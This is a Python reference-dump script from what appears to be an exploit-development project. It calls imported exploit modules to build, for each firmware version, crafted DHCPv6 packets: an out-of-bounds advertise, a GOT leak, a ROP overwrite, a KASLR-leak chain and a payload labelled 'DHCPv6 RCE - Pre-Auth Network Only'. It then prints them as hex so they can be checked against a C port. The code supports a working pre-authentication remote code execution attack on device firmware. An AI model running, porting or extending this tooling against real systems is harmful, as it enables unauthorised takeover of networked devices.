#!/usr/bin/env python3
"""Reference dumper: emit the SAME "<fw> <artifact> <hex>" lines as dump_core.c,
but produced by the original Python exploit code. parity.py diffs the two.

    python host_test/ref_dump.py <fw> [<fw> ...]
"""
import builtins
import os
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

# Silence the crafters' diagnostic prints so only our lines reach stdout.
_real_print = builtins.print
builtins.print = lambda *a, **k: None

import importlib
import poc
import exploit
import rop as rop_mod
import kaslr_leak
from rop import wrap, build_rtm_get

# kaslr_leak.py does `from rop import *`, which binds N_SENDNOTIF / N_PLT_MEMCPY
# to rop.py's import-time default (13.20) and never refreshes on set_firmware().
# That is a latent bug: the shipped tool emits 13.20's sendnotif/memcpy in the
# KASLR stage for every other firmware. The C port uses correct per-firmware
# values, so the reference must too — reload kaslr_leak after each set_firmware
# to recapture the current globals.

CID = bytes([0x00,0x01,0x00,0x01,0x11,0x22,0x33,0x44,0x55,0x66,0x77,0x88,0x99,0xAA])
IAID = b'\x00\x00\x00\x01'
TXID = b'\xAB\xCD\xEF'
TXID0 = b'\x00\x00\x00'
N = 0x801000000
LC = 0x810000000
LK = 0x820000000


def emit(fw, name, data):
    _real_print(f'{fw} {name} {data.hex()}')


def dump_fw(fw):
    rop_mod.set_firmware(fw)
    exploit._load_exploit_offsets(fw)
    importlib.reload(kaslr_leak)  # recapture per-firmware rop globals
    sn = poc.FIRMWARE_OFFSETS[fw]
    BUF = N + sn['buf_recv']

    emit(fw, 'oob_advertise', poc.craft_oob_advertise(TXID, CID, IAID))
    emit(fw, 'short_reply', poc.craft_short_reply(TXID, CID, IAID, lifetime=1))

    pkt, chunk_off, cb, arg, t2off, preserve = \
        exploit.craft_got_leak_direct(N, TXID, CID, IAID)
    emit(fw, 'got_leak_direct', pkt)

    rop_pkt = exploit.craft_rop_overwrite(N, LC, LK, 0, cb, arg, TXID0, CID, IAID,
                                          timer2_preserve=preserve)
    emit(fw, 'rop_overwrite', rop_pkt)

    fwoff = poc.load_offsets(fw)
    emit(fw, 'exploit_notif',
         poc.craft_exploit(N, TXID, CID, IAID,
                           'DHCPv6 RCE - Pre-Auth Network Only', fwoff))

    chain = kaslr_leak.build_kaslr_leak(N, LC, LK, BUF + 0x50, BUF + 0x1000, BUF + 0x40000)
    emit(fw, 'kaslr_chain', chain)
    emit(fw, 'kaslr_wrapped', wrap(chain, BUF))


if __name__ == '__main__':
    emit('-', 'rtm_get', build_rtm_get())
    for fw in sys.argv[1:]:
        dump_fw(fw)
